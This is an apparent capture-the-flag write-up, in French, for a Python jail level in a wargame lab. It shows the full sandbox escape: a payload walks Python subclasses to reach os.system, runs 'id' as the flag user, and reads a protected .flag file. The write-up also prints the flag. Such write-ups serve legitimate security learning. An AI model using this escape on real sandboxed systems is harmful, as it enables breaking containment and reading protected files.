*** Level07 ***

```sh
level07@snowcrash:~$ cat README
You will never escape this
level07@snowcrash:~$ id  
uid=2007(level07) gid=2007(level07) groups=2007(level07)
level07@snowcrash:~$ ps
  PID TTY          TIME CMD
 2007 pts/0    00:00:00 jail.py
```

Bon on est en prison et il faut réussir a sortir je pense
comment trouver ce jail.py
et est-ce que c'est vrai ou juste des prints ???

```sh
level07@snowcrash:~$ 2+2
4
```

donc on est bien dans le python dans un bash ca ne fonctionne pas ca
On doit etre dans une sandbox donc commencer les truc de base 
les import os, trouver les path etc...

```sh
level07@snowcrash:~$ X = [c for c in ().__class__.__bases__[0].__subclasses__() if c.__name__ == '_wrap_close'][0]
level07@snowcrash:~$ g = X.__init__.__globals__
level07@snowcrash:~$ 'system' in g
True
level07@snowcrash:~$ g['system']('id')
uid=2007(flag07) gid=1010(level07) groups=1010(level07),1001(levelgroup)
0
level07@snowcrash:~$ g['system']('cat /home/flag07/.flag')
fiumuikeil8rung8ahcuiperb
```
